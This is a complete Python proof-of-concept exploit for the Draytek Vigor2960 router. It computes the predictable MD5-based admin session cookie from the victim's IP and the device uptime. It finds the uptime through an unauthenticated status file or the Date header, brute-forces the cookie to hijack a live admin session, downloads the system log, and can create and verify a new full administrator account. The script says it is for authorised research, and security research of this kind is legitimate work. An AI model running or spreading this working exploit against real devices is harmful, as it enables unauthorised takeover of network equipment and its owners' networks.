#!/usr/bin/env python3
"""exp.py -- Draytek Vigor2960 predictable administrator session identifier.

The web UI derives its session cookie from public data and the device uptime:

    SESSION_ID_VIGOR = "<level>:" + UPPERHEX( MD5(
            user + ":password@" + client_ip + <uptime at login> + ":" + level ) )

":password@" is a literal string, so the token holds no secret.  The device
accepts a cookie when it is present in /var/session.json (status -2) and does not
compare the request's source address with the address stored in that row, so a
cookie derived offline from the victim's address works from anywhere.

This tool performs the whole chain:

    1. obtain an upper bound on the device uptime
         --uptime N            you already know / estimate it
         --portal URL          read the unauthenticated status file (LAN side)
         (fallback)            Date: header while the clock is still at the
                               firmware's 2011-01-01 boot base
    2. walk the login uptime downwards, one candidate per request, until the
       device answers status -2 -- that cookie belongs to a live admin session
    3. optionally prove authenticated access (system log download)
    4. optionally create an additional administrator account through the
       hijacked session, verify that it reaches level 7, and delete it again

Examples

    # admin is logged in over the WAN side; the attacker sits on the LAN and can
    # read the portal status file, so the search window is exact
    python3 exp.py --host http://192.168.1.1:8080 --victim-ip 10.99.0.2 \
                   --portal http://192.168.1.1:59887

    # same, and then create (and verify) an administrator account
    python3 exp.py --host http://192.168.1.1:8080 --victim-ip 10.99.0.2 \
                   --portal http://192.168.1.1:59887 \
                   --create-admin audit_demo --verify --yes

    # cleanup afterwards (uses the same hijacked session)
    python3 exp.py --host http://192.168.1.1:8080 --victim-ip 10.99.0.2 \
                   --portal http://192.168.1.1:59887 --delete audit_demo --yes

    python3 exp.py --selftest        # offline checks, no network

Notes

    * --victim-ip must be the address the device recorded when the victim logged
      in (the "ip" field of /var/session.json), not the attacker's address.
    * The lookup endpoint has no rate limit; a long search keeps the victim's
      session alive because every accepted request refreshes its idle timer.
    * Write actions (creating / deleting an account) require --yes.  A demo
      account must be removed immediately after the demonstration.
    * For research and authorised testing only: run it against your own device.
"""
import argparse
import base64
import calendar
import hashlib
import http.client
import json
import re
import secrets
import ssl
import string
import sys
import time
import urllib.parse
from email.utils import parsedate_to_datetime

# The firmware sets the clock to 2011-01-01T00:00:00Z on every boot
# (etc/init.d/boot: "date 010100002011"), so while nothing has corrected it the
# Date: header still encodes the uptime.
BOOT_BASE = 1293840000

CGI_PATH = "/cgi-bin/mainfunction.cgi"
STATUS_PATH = "/status_system_interface"

# Characters that survive the device side pipeline
#     (echo <password>; sleep 1; echo <password>) | passwd <user>
# where the password is expanded unquoted.  Anything else is eaten by the shell.
PW_CHARS = string.ascii_letters + string.digits + "%-_=+.@!"

RE_STATUS = re.compile(r'"status"\s*:\s*(-?\d+)')
RE_MESSAGE = re.compile(r'"message"\s*:\s*"([^"]*)"')

# Status codes, from www/mobile/js/resource.js in the firmware
STATUS_TEXT = {
    0: "OK",
    4: "OK (with message)",
    -1: "FAIL_GENERAL (unknown/expired cookie)",
    -2: "accepted (cookie is in /var/session.json)",
    -7: "SECTION_NOT_EXIST",
    -10: "SESSION_NOT_EXIST (no cookie sent)",
    -11: "PASSWORD_FAIL",
    -21: "DUPLICATED",
    -24: "FAIL_SHOW_MSG (reason in the message field)",
}


class Http:
    """Minimal keep-alive HTTP client (standard library only).

    A brute-force run makes tens of thousands of tiny POSTs; reusing the
    connection roughly doubles the throughput compared with one connection per
    request, which matters when the search window is large.
    """

    def __init__(self, url, timeout=8.0):
        u = urllib.parse.urlsplit(url if "//" in url else "http://" + url)
        self.scheme = (u.scheme or "http").lower()
        self.host = u.hostname
        self.port = u.port or (443 if self.scheme == "https" else 80)
        self.base_path = (u.path or "").rstrip("/")
        self.timeout = timeout
        self.conn = None

    def close(self):
        if self.conn is not None:
            try:
                self.conn.close()
            except Exception:                              # noqa: BLE001
                pass
            self.conn = None

    def _connect(self):
        if self.scheme == "https":
            ctx = ssl._create_unverified_context()
            self.conn = http.client.HTTPSConnection(
                self.host, self.port, timeout=self.timeout, context=ctx)
        else:
            self.conn = http.client.HTTPConnection(
                self.host, self.port, timeout=self.timeout)

    def request(self, path, form=None, cookie=None, referer=None):
        headers = {"User-Agent": "Mozilla/5.0 (compatible; vigor2960-poc/1.0)",
                   "Accept": "*/*", "Connection": "keep-alive"}
        body = None
        method = "GET"
        if form is not None:
            body = urllib.parse.urlencode(form)
            headers["Content-Type"] = "application/x-www-form-urlencoded"
            method = "POST"
        if cookie:
            headers["Cookie"] = "SESSION_ID_VIGOR=" + cookie
        if referer:
            headers["Referer"] = referer
        last = None
        for _ in range(2):                                  # one retry on a dead socket
            try:
                if self.conn is None:
                    self._connect()
                self.conn.request(method, self.base_path + path, body=body, headers=headers)
                r = self.conn.getresponse()
                data = r.read()
                hdrs = {k.lower(): v for k, v in r.getheaders()}
                return r.status, hdrs, data
            except (http.client.HTTPException, OSError) as exc:
                last = exc
                self.close()
        raise last

    def cgi(self, form, cookie=None):
        return self.request(CGI_PATH, form=form, cookie=cookie,
                            referer="http://%s/" % (self.host or "device"))


def make_cookie(user, ip, starttime, level=7):
    """SESSION_ID_VIGOR for a given login-time uptime (mainfunction.cgi)."""
    material = "%s:password@%s%d:%d" % (user, ip, starttime, level)
    return "%d:%s" % (level, hashlib.md5(material.encode()).hexdigest().upper())


def status_of(data):
    m = RE_STATUS.search(data.decode("utf-8", "replace"))
    return int(m.group(1)) if m else None


def message_of(data):
    m = RE_MESSAGE.search(data.decode("utf-8", "replace"))
    return m.group(1) if m else None


# ----------------------------------------------------------------------------
# uptime oracles
# ----------------------------------------------------------------------------

def uptime_from_portal(portal, stale_allowance=300):
    """Read /var/status_system_interface through the portal socket (no auth).

    The file is rewritten lazily, so its "uptime" can be minutes out of date.
    It does carry the moment of the sample in "system"."date" (device local
    time, which is UTC on this firmware), so the age of the sample can be
    estimated against the attacker's own clock:

        age = now - system.date        (requires a roughly correct clock)
        uptime_now = uptime + age

    When that estimate is not sane a fixed allowance is added instead.  Either
    way the result is an *upper* bound, which is what the search needs --
    starting too high only costs a few extra requests.
    """
    http = Http(portal)
    try:
        st, hdrs, data = http.request(STATUS_PATH)
        if st != 200:
            st, hdrs, data = http.request(STATUS_PATH + "/")
        if st != 200:
            raise RuntimeError("HTTP %s" % st)
        sysinfo = json.loads(data.decode("utf-8", "replace"))["system"]
        uptime = int(sysinfo["uptime"])
        fmt = "%a %b %d %H:%M:%S %Y"
        for label, epoch in (("utc", _as_utc(sysinfo.get("date"), fmt)),
                             ("local", _as_local(sysinfo.get("date"), fmt))):
            if epoch is None:
                continue
            age = int(time.time()) - epoch
            if 0 <= age <= 3600:
                return uptime + age, "portal status file (+%d s sample age, %s clock)" % (age, label)
        return uptime + stale_allowance, \
            "portal status file (+%d s allowance, sample age unknown)" % stale_allowance
    finally:
        http.close()


def _as_utc(text, fmt):
    try:
        return calendar.timegm(time.strptime(text, fmt))
    except Exception:                                       # noqa: BLE001
        return None


def _as_local(text, fmt):
    try:
        return int(time.mktime(time.strptime(text, fmt)))
    except Exception:                                       # noqa: BLE001
        return None


def uptime_from_date(host):
    """Fallback: the Date: header minus the firmware's 2011-01-01 boot base."""
    http = Http(host)
    try:
        st, hdrs, _ = http.request("/")
        date = hdrs.get("date")
        if not date:
            raise RuntimeError("no Date header")
        epoch = int(parsedate_to_datetime(date).timestamp())
        uptime = epoch - BOOT_BASE
        if not 0 <= uptime < 400 * 86400:
            raise RuntimeError("clock has been corrected (%s)" % date)
        return uptime
    finally:
        http.close()


def resolve_uptime(args):
    """Best available upper bound on the current uptime.

    A bound that is too high only costs extra requests, so when several oracles
    are available the largest one wins.
    """
    bounds = []
    if args.uptime is not None:
        bounds.append((args.uptime, "supplied with --uptime"))
    if args.portal:
        try:
            bounds.append(uptime_from_portal(args.portal, args.stale))
        except Exception as exc:                            # noqa: BLE001
            print("[!] portal oracle failed: %s" % exc)
    try:
        bounds.append((uptime_from_date(args.host), "Date: header vs the 2011 baseline"))
    except Exception:                                       # noqa: BLE001
        pass
    if not bounds:
        sys.exit("[!] no uptime oracle left.\n"
                 "    Read the portal status file with --portal, or supply the attacker's\n"
                 "    own upper bound with --uptime <seconds> (e.g. from an observed reboot).")
    return max(bounds, key=lambda b: b[0])


# ----------------------------------------------------------------------------
# steps
# ----------------------------------------------------------------------------

def guess_cookie(http, args, start, tries):
    print("[*] searching login uptime %d .. %d  (user=%s, level=%d, ip=%s)"
          % (start, max(start - tries, 0), args.user, args.level, args.victim_ip))
    t0 = time.time()
    for n in range(tries):
        st_val = start - n
        if st_val < 0:
            break
        cookie = make_cookie(args.user, args.victim_ip, st_val, args.level)
        _, _, data = http.cgi({"action": "jsonstatus",
                               "rtick": str(int(time.time() * 1000))}, cookie=cookie)
        code = status_of(data)
        if code == -2:
            elapsed = time.time() - t0
            rate = (n + 1) / elapsed if elapsed else 0
            print("[+] hit at starttime=%d after %d request(s), %.1f s (%.0f req/s)"
                  % (st_val, n + 1, elapsed, rate))
            return cookie, st_val
        if code is None or code == -10:
            sys.exit("[!] unexpected answer (status=%s): %s"
                     % (code, data[:120].decode("utf-8", "replace")))
        if (n + 1) % 50 == 0:
            elapsed = time.time() - t0
            print("    ... %d tried, uptime %d, %.0f req/s"
                  % (n + 1, st_val, (n + 1) / elapsed if elapsed else 0))
    print("[-] no live session inside the window (%d candidates)" % tries)
    return None, None


def prove_access(http, cookie):
    """Read something that only an authenticated request returns."""
    _, _, with_ck = http.cgi({"action": "dumpSyslog"}, cookie=cookie)
    _, _, without = http.cgi({"action": "dumpSyslog"})
    print("[+] proof of access: action=dumpSyslog -> %d bytes with the cookie, %d without"
          % (len(with_ck), len(without)))
    return len(with_ck) > 512 and len(with_ck) > len(without)


def admin_form(name, password):
    """action=add_table with the flat form the UI itself submits."""
    return {
        "action": "add_table",
        "config": "appuser",
        "table": name,
        "sectiontype": "userprofile",
        "userprofile": name,
        "shown_name": name,
        "pass": password,
        "state": "enable",
        "group": "admin",        # gid 500
        "sysuser": "true",       # really create the unix account
        "guest_op": "false",
        "fixip": "false",
        "quota_time": "0",
    }


def create_admin(http, cookie, name, password):
    _, _, data = http.cgi(admin_form(name, password), cookie=cookie)
    code, msg = status_of(data), message_of(data)
    print("[*] create admin %r -> status %s (%s)" % (name, code, STATUS_TEXT.get(code, "?")))
    if msg:
        print("    message: %s" % msg)
    return code == 0


def delete_admin(http, cookie, name):
    _, _, data = http.cgi({"action": "delete_table", "config": "appuser", "table": name},
                          cookie=cookie)
    code = status_of(data)
    print("[*] delete admin %r -> status %s (%s)" % (name, code, STATUS_TEXT.get(code, "?")))
    return code == 0


def login_check(host, user, password):
    """Log in with the new account; the level is the Set-Cookie prefix."""
    http = Http(host)
    try:
        b64 = lambda s: base64.b64encode(s.encode()).decode()   # noqa: E731
        _, hdrs, data = http.cgi({"action": "login",
                                  "formusername": b64(user),
                                  "formpassword": b64(password),
                                  "formcaptcha": b64("null")})
        ck = hdrs.get("set-cookie") or ""
        level = ck.split("SESSION_ID_VIGOR=")[1].split(":")[0] if ":" in ck else "-"
        return level, data[:32].decode("utf-8", "replace")
    finally:
        http.close()


def gen_password(n=18):
    return "".join(secrets.choice(PW_CHARS) for _ in range(n))


def selftest():
    ok = 0
    # Two vectors recovered from firmware-issued cookies
    assert make_cookie("admin", "10.99.0.2", 82) == "7:3EA05239831B01729D046AA2B473AA0A"
    ok += 1
    assert make_cookie("admin", "192.168.106.128", 68) == "7:99B7AD808C2C44B32B12DCC933854470"
    ok += 1
    # One second off must NOT match the issued cookie
    assert make_cookie("admin", "192.168.106.128", 70) == "7:AF9721835EEDFBA34587C166C8BB2E63"
    ok += 1
    assert make_cookie("admin", "192.168.8.105", 5838525) == \
        "7:7750A8605BAC27C8E7CBF3137DC197A6"          # recovered on physical hardware
    ok += 1
    assert status_of(b'{"response": {"status": -2}}') == -2
    assert status_of(b'{"response": {"status": -1}}') == -1
    assert status_of(b'nil') is None
    ok += 1
    dup = b'{"response": {"data": [{"message": "Duplicated Profile"}], "status": -24}}'
    assert status_of(dup) == -24 and message_of(dup) == "Duplicated Profile"
    ok += 1
    f = admin_form("audit_demo", "Demo12345")
    for k in ("action", "config", "table", "sectiontype", "userprofile",
              "shown_name", "pass", "state", "group", "sysuser"):
        assert k in f, k
    assert f["action"] == "add_table" and f["group"] == "admin" and f["sysuser"] == "true"
    ok += 1
    pw = gen_password()
    assert len(pw) == 18 and all(c in PW_CHARS for c in pw)
    assert not set(pw) & set(" \"'$`\\&|;<>()*?")     # the device shell would eat these
    ok += 1
    print("selftest: %d checks passed (cookie vectors, status parsing, form, password charset)" % ok)
    return 0


def main():
    ap = argparse.ArgumentParser(
        description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--host", default="http://192.168.1.1",
                    help="web UI base URL, e.g. http://192.168.1.1:8080 (default %(default)s)")
    ap.add_argument("--victim-ip", required=False,
                    help="source address the device recorded at the victim's login")
    ap.add_argument("--user", default="admin", help="victim user name (default admin)")
    ap.add_argument("--level", type=int, default=7, help="1=user 3=operator 7=admin (default 7)")
    ap.add_argument("--portal", help="portal base URL for the uptime oracle, e.g. http://ip:59887")
    ap.add_argument("--uptime", type=int, help="upper bound of the device uptime (seconds)")
    ap.add_argument("--stale", type=int, default=300,
                    help="assumed age of the portal sample when it cannot be measured "
                         "(default 300 s)")
    ap.add_argument("--margin", type=int, default=15,
                    help="start this many seconds above the bound (default 15)")
    ap.add_argument("--max-tries", type=int, default=200000,
                    help="give up after this many candidates (default 200000)")
    ap.add_argument("--create-admin", metavar="NAME", help="create this admin after the hit")
    ap.add_argument("--password", help="password for the new account (default: random)")
    ap.add_argument("--verify", action="store_true", help="log in with the new account")
    ap.add_argument("--delete", metavar="NAME", help="delete an account through the hijacked session")
    ap.add_argument("--yes", action="store_true", help="perform write actions (create/delete)")
    ap.add_argument("--selftest", action="store_true", help="offline checks, no network")
    args = ap.parse_args()

    if args.selftest:
        return selftest()
    if not args.victim_ip:
        sys.exit("--victim-ip is required (the 'ip' field of the victim's session row)")

    print("=" * 78)
    print(" Draytek Vigor2960 -- predictable session identifier")
    print("=" * 78)
    print(" target      : %s" % args.host)
    print(" victim ip   : %s   (must be the address the device recorded)" % args.victim_ip)
    print(" token       : MD5(%r + uptime + ':%d')"
          % (args.user + ":password@" + args.victim_ip, args.level))
    print()

    # Every action below needs the forged cookie first.
    bound, how = resolve_uptime(args)
    print(" uptime      : %d s via %s" % (bound, how))

    http = Http(args.host)
    try:
        cookie, starttime = guess_cookie(http, args, bound + args.margin, args.max_tries)
        if not cookie:
            return 1
        print()
        print("[+] SESSION_ID_VIGOR = %s" % cookie)
        print("[+] document.cookie = 'SESSION_ID_VIGOR=%s;path=/';" % cookie)
        print("[+] derived from starttime=%d, user=%s, ip=%s, level=%d"
              % (starttime, args.user, args.victim_ip, args.level))
        print()
        prove_access(http, cookie)

        if args.delete:
            print()
            if not args.yes:
                print("[dry-run] add --yes to actually delete %r" % args.delete)
            else:
                delete_admin(http, cookie, args.delete)
            return 0

        if args.create_admin:
            print()
            if not args.yes:
                print("[dry-run] add --yes to actually create %r" % args.create_admin)
                return 0
            password = args.password or gen_password()
            if not create_admin(http, cookie, args.create_admin, password):
                return 1
            print("[+] account %r created, password: %s" % (args.create_admin, password))
            if args.verify:
                level, body = login_check(args.host, args.create_admin, password)
                print("[+] login check: level=%s, body=%r" % (level, body))
                if level == "7":
                    print("[+] the forged session created a FULL administrator")
            print()
            print("[!] remove it again as soon as the demonstration is over:")
            print("    python3 exp.py --host %s --victim-ip %s --portal %s "
                  "--delete %s --yes"
                  % (args.host, args.victim_ip, args.portal or "<portal>", args.create_admin))
    finally:
        http.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
